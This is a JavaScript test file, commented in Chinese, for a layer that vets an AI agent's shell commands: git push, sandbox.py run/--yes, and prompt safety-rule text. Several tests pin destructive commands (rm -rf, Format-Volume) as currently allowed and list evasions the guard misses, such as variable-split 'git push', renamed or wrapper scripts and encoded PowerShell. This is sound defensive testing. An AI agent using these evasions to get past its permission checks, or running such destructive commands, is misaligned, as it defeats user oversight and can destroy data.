    // 第一条文本里连着「git push」,走的仍是 git push 那条判定;第二条两个字不挨着,靠的是这一条新规则——钉住 why,免得哪天只剩碰巧
    expect(ow("node -e \"require('child_process').execSync('git push')\"").why).toContain("git push")
    expect(ow("node -e \"require('child_process').execFileSync('git', ['push'])\"").why).toContain("起子进程")
    mustPass([
      "node -e \"console.log(require('fs').readdirSync('.').length)\"", "node -e \"console.log(process.version)\"",
      "python -c \"import sys; print(sys.version)\"",
      "bash -c \"cd repo && git status 2>&1 | tail -5; npm run build\"", "sh -c \"exec npm run build\"",
    ])
  })
  test("内联脚本是编码过的,看不出内容", () => {
    mustAsk(["powershell -EncodedCommand Z2l0IHB1c2g="])
  })
  test("拦不住的写法,照实记下(这是现状,不是想要的行为;README 与 wb-agent-lib.mjs 的注释按这个说)", () => {
    mustPass([
      "set G=gi&& set G=%G%t&& %G% push",         // 分两步拼出来的变量,文本里没有完整的 git
      "git p",                                     // 别名在别处定义(同一个命令文本里定义的由 GIT_ALIAS_RE 拦)
      "python build_all.py",                       // 脚本内部再外发:名字不暗示外发的脚本认不出
    ])
  })
})

// issue #26 第 2 点:README 的「安全底线」以前写成「带安全底线:不碰系统目录、破坏性操作先确认」,
// 但代码里这句话只出现在提示词里,没有任何机制保证:删除、格式化类命令落到非外发分支照样自动放行。
// 文档改成如实说法;给删除类命令加 ask 规则是待仓库主人拍板的行为改动,这一轮不做——
// 下面第二组用例把「现状是自动放行」钉住:哪天真加了规则,这组用例会红,README 那句话要一起改。
describe("issue #26:README 的安全底线改成如实说法(提示词不动,删除类命令不加规则)", () => {
  const readme = readFileSync(join(ROOT, "README.md"), "utf8")
  const studio = readFileSync(join(ROOT, "wb-studio.mjs"), "utf8")
  test("README 不再把「不碰系统目录、破坏性操作先确认」说成有机制保证的安全底线", () => {
    expect(readme).not.toMatch(/带安全底线/)
    const line = readme.split(/\r?\n/).find((l) => l.includes("全局作用域")) || ""
    expect(line, "README 的全局作用域一句要写明这几条只是写给 Agent 的规则、没有机制保证").toContain("没有机制保证")
    for (const k of ["不碰系统目录", "批量删除", "格式化", "不会弹确认", "外发写"]) expect(line, "README 的全局作用域一句缺:" + k).toContain(k)
  })
  test("提示词里的安全底线那一行照旧(这是写给 Agent 的规则,不在这次改动的范围里)", () => {
    expect(studio).toMatch(/安全底线:不改 C:\\\\Windows、Program Files 等系统目录;批量删除、格式化等破坏性操作先向用户确认。/)
  })
  test("现状:删除、格式化类命令没有任何拦截,自动放行(README 那句话按这个说)", () => {
    for (const t of ["rm -rf x", "Remove-Item -Recurse x", "rmdir /s /q x", "del /s x", "Format-Volume D"]) {
      expect(ow(t).outward, "现状是不拦:" + t).toBe(false)
      expect(classifyPermission({ patterns: [t], action: "shell" }, true).reply, "现状是自动放行:" + t).toBe("once")
    }
  })
})

// 试运行沙箱(设置面板最后一个页签)一期,决定第 2 条:forge 的 sandbox.py 进脚本白名单,但 run 子命令会真的
// 执行插件代码、--yes 会在用户没逐项确认的情况下放行,所以只许用户在面板上点按钮触发(面板后端自己起进程,
// 不经过判定层)。Agent 自己发起的命令里只要出现 sandbox.py 且带 run 或 --yes,就不自动放行:
// 默认直接拒绝,并在应答里告诉它去面板点按钮;其它子命令(doctor/status/prepare/…)行为不变。
// 判法是两层:整条文本里有这个脚本,再在整条文本里找 run / --yes(不分段,见 wb-agent-lib.mjs 的注释)。
// 局限(只写在注释里,测不了):判定层只在 OpenCode 服务引擎的 permission.asked 上生效;
// CLI 底座与 ZCode 底座(--mode yolo)不发权限事件,那两条路上这条拦截不生效,只有规则文字在约束
// (用户第 2 条在那两种底座下只满足一半,面板与使用说明里照实写了)。
describe("试运行沙箱:sandbox.py 带 run / --yes 不许 Agent 自己跑", () => {
  const sb = (text) => detectSandboxRun({ patterns: [text], action: "shell" })
  const HINT = "试运行请在设置里的『试运行沙箱』面板点按钮触发"
  test("带 run 的不放行:有界面也不进确认队列,直接拒绝并带提示", () => {
    for (const t of [
      "python sandbox.py run demo --entry demo.echo",
      'py "C:/forge/src/skills/neko-plugin-sandbox/scripts/sandbox.py" run demo',
      "python sandbox.py doctor && python sandbox.py run demo",
      "echo $(python sandbox.py run demo)",
      "python -m sandbox run demo",              // 同一个脚本的模块写法
      "python SANDBOX.PY run demo",              // Windows 下文件名不分大小写
      // -m 和别的短选项合着写(python 认 -Omsandbox 这种写法;引号也行):还是同一个脚本的模块写法
      "python -Omsandbox run demo --yes",
      "python -Im sandbox run demo --yes",
      "python -Bm'sandbox' run demo",
      "python -qOmsandbox run demo",
      "python -Emsandbox run demo",
    ]) {
      const d = sb(t)
      expect(d.sandbox, "应认出:" + t).toBe(true)
      expect(d.why, t).toContain("带 run")
      const withUi = classifyPermission({ patterns: [t], action: "shell" }, true)
      const noUi = classifyPermission({ patterns: [t], action: "shell" }, false)
      expect(withUi.reply, t).toBe("reject")
      expect(noUi.reply, t).toBe("reject")
      expect(withUi.outward, t).toBe(null)
      expect(withUi.message, t).toContain(HINT)
    }
  })
  test("借别的程序去点名叫脚本的也拦:运行器的 run 豁免不许把 sandbox.py 当成选项的值一起抹掉(评审意见 5)", () => {
    // 以前「值」那一路能吃任何带点的词,sandbox.py 也算:这六条里脚本和 run 会一起被抹掉,判成「没有 run」而自动放行
    for (const t of [
      `node -e "require('child_process').execSync('python sandbox.py run demo')"`,
      "node ./tools/run.mjs sandbox.py run demo",
      "bun ./tools/exec.mjs sandbox.py run demo",
      "yarn node_modules/.bin/python sandbox.py run demo",
      "npm --prefix ./web sandbox.py run demo",
      "node ./_py/python.exe sandbox.py run demo",
    ]) {
      const d = sb(t)
      expect(d.sandbox, "应认出:" + t).toBe(true)
      expect(d.why, t).toContain("带 run")
      expect(classifyPermission({ patterns: [t], action: "shell" }, true).reply, t).toBe("reject")
      expect(classifyPermission({ patterns: [t], action: "shell" }, false).reply, t).toBe("reject")
    }
  })
  test("脚本路径存进变量、续行、词旁紧贴符号、被管道切开:整条命令判,这些都拦得住(评审意见 1、13)", () => {
    for (const t of [
      // 路径先存进变量:脚本和 run 不在同一句里
      'SB="C:/forge/src/skills/neko-plugin-sandbox/scripts/sandbox.py"; python "$SB" run demo',
      "set SB=C:\\forge\\sandbox.py\r\npython %SB% run demo",
      "$SB = 'C:/forge/sandbox.py'\npython $SB run demo",
      // 行尾反斜杠续行(bash)与 cmd 的 ^
      "python \\\n  C:/forge/sandbox.py \\\n  run demo",
      "python ^\r\n  C:/forge/sandbox.py ^\r\n  run demo",
      // 重定向符紧贴着词
      "python sandbox.py run>out.txt",
      "python sandbox.py run 2>err.txt",
      "python sandbox.py run|tee log.txt",
      "python sandbox.py --yes>ack.txt",
      "python sandbox.py --yes 2>&1",
      // 括号、引号、逗号(PowerShell 把 run, demo 当两个参数传)紧贴着
      "(python sandbox.py run demo)",
      '{ python sandbox.py --yes; }',
      'python sandbox.py "run" demo',
      "python sandbox.py run,demo",
      "python -msandbox run demo",               // python 认 -msandbox
    ]) {
      const d = sb(t)
      expect(d.sandbox, "应认出:" + t).toBe(true)
      expect(classifyPermission({ patterns: [t], action: "shell" }, true).reply, t).toBe("reject")
      expect(classifyPermission({ patterns: [t], action: "shell" }, false).reply, t).toBe("reject")
    }
    expect(sb('SB="x/sandbox.py"; python "$SB" run demo').why).toContain("带 run")
    expect(sb("python sandbox.py --yes>ack.txt").why).toContain("带 --yes")
  })
  test("带 --yes 的不放行(含 argparse 认的前缀缩写 --y / --ye)", () => {
    for (const t of [
      "python sandbox.py plugin-add --src x --yes",
      "python sandbox.py --yes",
      "python sandbox.py prepare --y",
      "python sandbox.py sync --ye",
    ]) {
      const d = sb(t)
      expect(d.sandbox, "应认出:" + t).toBe(true)
      expect(d.why, t).toContain("带 --yes")
      expect(classifyPermission({ patterns: [t], action: "shell" }, true).reply, t).toBe("reject")
      expect(classifyPermission({ patterns: [t], action: "shell" }, false).reply, t).toBe("reject")
    }
  })
  test("run 和 --yes 两个都带的同样不放行", () => {
    for (const t of ["python sandbox.py run demo --yes", "python sandbox.py --yes run demo"]) {
      const plan = classifyPermission({ patterns: [t], action: "shell" }, true)
      expect(plan.reply, t).toBe("reject")
      expect(plan.sandbox.sandbox, t).toBe(true)
      expect(plan.message, t).toContain(HINT)
    }
  })
  test("不带 run / --yes 的不受影响:其它子命令照常自动放行", () => {
    for (const t of [
      "python sandbox.py doctor",
      "python sandbox.py status",
      "python sandbox.py prepare",
      "python sandbox.py sync",
      "python sandbox.py install",
      "python sandbox.py plugin-add --src workspace/demo",
      "python sandbox.py plugin-rm --id demo",
      "python -m sandbox doctor",
    ]) {
      expect(sb(t).sandbox, "不该拦:" + t).toBe(false)
      expect(classifyPermission({ patterns: [t], action: "shell" }, true).reply, t).toBe("once")
      expect(classifyPermission({ patterns: [t], action: "shell" }, false).reply, t).toBe("once")
    }
  })
  test("启动、停止沙箱服务(二期面板按钮执行的那两条)也不在拦的那一列:照实记下现状,不是想要的行为(拆解 D 第 4 条:不拦、不扩大)", () => {
    // 面板的帮助文字里写着「启动、停止沙箱服务的命令,哪种底座下工坊都不拦哈基米跑,只有规则文字在约束」。前半句靠这里钉着:
    // 判定层只认 run 和 --yes,start / stop 落在「照常自动放行」那一边。拦不拦是拆解定过的,这条用例不替它改主意;
    // 哪天判定层改了,这里会红,提醒把帮助文字和使用说明里那一句一起改
    for (const t of [
      "python sandbox.py start --root runtime/sandbox --json",
      "python sandbox.py stop --root runtime/sandbox --json",
    ]) {
      expect(sb(t).sandbox, "现状是不拦:" + t).toBe(false)
      expect(classifyPermission({ patterns: [t], action: "shell" }, true).reply, t).toBe("once")
      expect(classifyPermission({ patterns: [t], action: "shell" }, false).reply, t).toBe("once")
    }
    // 引擎侧照样先问(规则表里有 sandbox.py 的 ask),不是直接放行
    for (const t of ["python sandbox.py start --root runtime/sandbox --json", "python sandbox.py stop --root runtime/sandbox --json"]) {
      expect(resolveBashEffect(t), "引擎不该直接 allow:" + t).toBe("ask")
    }
    // 后半句:规则文字写的是这个脚本只由面板的后端执行、Agent 不自己跑它(说的是整份脚本,自然连 start / stop 在内)。
    // 那一段是提示词模板的最后一段,到收尾的反引号为止。正向的两句必须在这;反向的只防一种改坏 —— 把启动、停止说成 Agent 可以自己跑
    // (那帮助文字里「同样只有规则文字在约束」就不成立了):按句看,提到启动、停止的那一句里不许出现放行的词(「不自己跑」不算)。
    // 以后谁把规则写得更清楚(比如写上「启动、停止也去面板点按钮」「你不自己跑它,启动、停止也一样」),不该红
    const page = readFileSync(join(ROOT, "wb-studio.mjs"), "utf8")
    const head = "### 试运行沙箱(工坊硬规则)"
    const from = page.indexOf(head)
    expect(from, "规则文字里找不到「试运行沙箱(工坊硬规则)」那一段").toBeGreaterThanOrEqual(0)
    const to = page.indexOf("`", from + head.length)
    expect(to, "那一段规则后面找不到收尾的反引号").toBeGreaterThan(from)
    const rule = page.slice(from, to)
    expect(rule, "规则文字没说「你不自己跑它」").toContain("你不自己跑它")
    expect(rule, "规则文字没说这个脚本只由面板的后端执行").toContain("只由工坊「试运行沙箱」面板的后端执行")
    const permissive = rule.split("。").filter((s) => /start|stop|启动|停止/.test(s) && (/可以|允许|不妨|尽管|也行/.test(s) || s.split("不自己跑").join("").includes("自己跑")))
    expect(permissive, "规则文字把启动、停止沙箱服务说成了 Agent 可以自己跑(帮助文字里说的是「同样只有规则文字在约束」):\n" + rule).toEqual([])
  })
  test("运行器自己的 run 不算:npm / pnpm / yarn / bun / node,加上 uv / cargo / docker / go / deno / poetry / pipenv 紧跟的 run 都豁免(评审意见 13)", () => {
    for (const t of [
      "python sandbox.py doctor && npm run build",
      "bun run test && python sandbox.py doctor",
      "npm --prefix ./web run build && python sandbox.py status",
      "python sandbox.py doctor && node run.js",
      // 规则表里核对语料锁的命令就是 uv run:别处一个 run 把 sandbox.py status 拦成要确认,是多余的中断
      "python sandbox.py status && uv run python workbench/fetch_corpus.cjs --verify-only",
      "uv run --extra dev pytest && python sandbox.py doctor",
      "cargo run --bin tool && python sandbox.py status",
      "docker run --rm -v $PWD:/x img cmd && python sandbox.py doctor",
      "go run ./cmd/tool && python sandbox.py status",
      "deno run --allow-net main.ts && python sandbox.py doctor",
      "poetry run python -c 'print(1)' && python sandbox.py status",
      "pipenv run pytest && python sandbox.py doctor",
      // 脚本在 run 的后面、自己不带 run:抹掉的只是前面那个 run
      "uv run python sandbox.py status",
      "cargo run -- script.py && python sandbox.py doctor",
    ]) expect(sb(t).sandbox, "不该拦:" + t).toBe(false)
    // 新加的几个名字一样只豁免「紧跟的 run」:run 后面紧跟脚本的,或者脚本自己带 run 的,照拦
    for (const t of [
      "uv run sandbox.py", "uv run sandbox.py run demo", "uv run python sandbox.py run demo",
      "docker run -it python sandbox.py run demo", "go run sandbox.py run demo",
      "deno run --allow-all sandbox.py run demo", "pipenv run sandbox.py --yes",
    ]) {
      expect(sb(t).sandbox, "应认出:" + t).toBe(true)
      expect(classifyPermission({ patterns: [t], action: "shell" }, true).reply, t).toBe("reject")
    }
  })
  test("豁免只给包管理器:run 后面紧跟 sandbox.py 的,或者别的词里带 run 的,照拦 / 照不拦", () => {
    // bun run <脚本名>:脚本名就是 sandbox.py,这是真的在点名叫它,不豁免
    for (const t of [
      "bun run sandbox.py", "npm run sandbox.py -- run demo", "node run sandbox.py",
      // 豁免只吃选项和长得像路径的值:exec、npx、光由字母组成的词都抹不掉后面的 run
      "npm exec -- python sandbox.py run demo", "npx python sandbox.py run demo",
      "npm --foo x python sandbox.py run demo",
    ]) {
      expect(sb(t).sandbox, "应认出:" + t).toBe(true)
    }
    for (const t of [
      "python sandbox.py plugin-rm --id demo --dry-run",     // --dry-run 是 plugin-rm 的选项,不是 run 子命令
      'python sandbox.py doctor --root "runtime/sandbox/run-x"',
      "python sandbox.py status --format json.run",
      "pnpm -C packages/a run build && python sandbox.py doctor",   // 选项的值长得像路径,照旧豁免
      // 一长串选项、后面没有 run:豁免要花的时间不能跟着选项个数翻倍(正则不能有第二种切法)
      "npm " + Array.from({ length: 40 }, (_, i) => "-x" + i).join(" ") + " build && python sandbox.py doctor",
    ]) expect(sb(t).sandbox, "不该拦:" + t.slice(0, 60)).toBe(false)
    // --yes 的边界:别的选项不算
    expect(sb("python sandbox.py doctor --yaml").sandbox).toBe(false)
    expect(sb("python sandbox.py prepare --y").sandbox).toBe(true)
  })
  test("宁可多拦:整条命令里别处出现 run / --yes,只要同时有 sandbox.py 就拒(判法改成不分段的代价)", () => {
    const cases = [
      ["echo run && python sandbox.py status", "带 run"],
      ['python sandbox.py status --root "D:/run/sandbox"', "带 run"],
      // 管道把词和脚本切在两段里:以前按段判会漏成自动放行
      ['echo "--yes" | python sandbox.py prepare', "带 --yes"],
      ["echo run | python sandbox.py status", "带 run"],
    ]
    for (const [t, why] of cases) {
      expect(sb(t).sandbox, "应认出:" + t).toBe(true)
      expect(sb(t).why, t).toContain(why)
    }
  })
  test("拦不住的写法,照实记下(这是现状,不是想要的行为;面板、规则文字和 wb-agent-lib.mjs 的注释都按这个说)", () => {
    // 按命令文本判的启发式到这儿为止:下面每一条里,文本要么没有这个脚本的名字,要么没有完整的 run / --yes
    for (const t of [
      "python try.py run demo",                    // 把脚本改名再跑
      "try.cmd demo",                              // 包装脚本:文本里只有包装脚本的名字
      // 分两步拼出来的变量:第一行拼出 run、第二行拼出 --yes,文本里两个词都不完整
      "set R=ru&& set R=%R%n&& set Y=--&& set Y=%Y%yes&& python sandbox.py %R% demo %Y%",
      "npm run sandbox:try",                       // 调用写在 package.json 的脚本里
    ]) {
      expect(sb(t).sandbox, "现状是拦不住:" + t).toBe(false)
      expect(classifyPermission({ patterns: [t], action: "shell" }, true).reply, t).toBe("once")
    }
    // 对照:文本里脚本和 run 两个词都完整的,哪怕不在同一句里,照样拦(整条命令判,不分段)
    expect(sb("python try.py run demo && python sandbox.py status").sandbox).toBe(true)
  })
  test("命令藏在其它字段里也能挖到(与外发写同一套挖法)", () => {
    expect(detectSandboxRun({ input: { command: "python sandbox.py run demo" } }).sandbox).toBe(true)
    expect(detectSandboxRun({ metadata: { command: "python sandbox.py run demo" } }).sandbox).toBe(true)
  })
  test("外发写的判定不因此改变(两条规则各管各的)", () => {
    expect(classifyPermission({ patterns: ["git push"], action: "shell" }, true).reply).toBe("confirm")
    expect(classifyPermission({ patterns: ["git push"], action: "shell" }, false).reply).toBe("reject")
    expect(classifyPermission({ patterns: ["ls -la"], action: "shell" }, true).reply).toBe("once")
    expect(classifyPermission({ action: "external_directory", patterns: ["读工作区外"] }, true).reply).toBe("always")
  })
  test("引擎侧同样不直接放行,规则表里有 sandbox.py 的 ask(纵深防御)", () => {
    for (const t of ["python sandbox.py run demo", "python sandbox.py status", "python -m sandbox run demo"]) {
      expect(resolveBashEffect(t), "引擎不该直接 allow:" + t).toBe("ask")
    }
    const keys = Object.keys(enginePermissionConfig().bash)
    expect(keys.some((k) => k.toLowerCase().includes("sandbox.py"))).toBe(true)
  })
  test("应答时把提示回给 Agent:拒绝消息取 plan.message(源码断言,driveAgent 起进程有副作用不能直接跑)", () => {
    const src = readFileSync(join(ROOT, "wb-agent-lib.mjs"), "utf8")
    expect(src, "拒绝应答里没用 plan.message,Agent 收不到去面板点按钮的提示").toMatch(/message:\s*plan\.message\s*\|\|/)
    // 这条规则要在页面对话里看得见(不是「写到仓库外」,是「被拦下没执行」)
    const page = readFileSync(join(ROOT, "wb-studio.mjs"), "utf8")
    expect(page).toMatch(/试运行请在设置里的『试运行沙箱』面板点按钮触发/)
  })
})
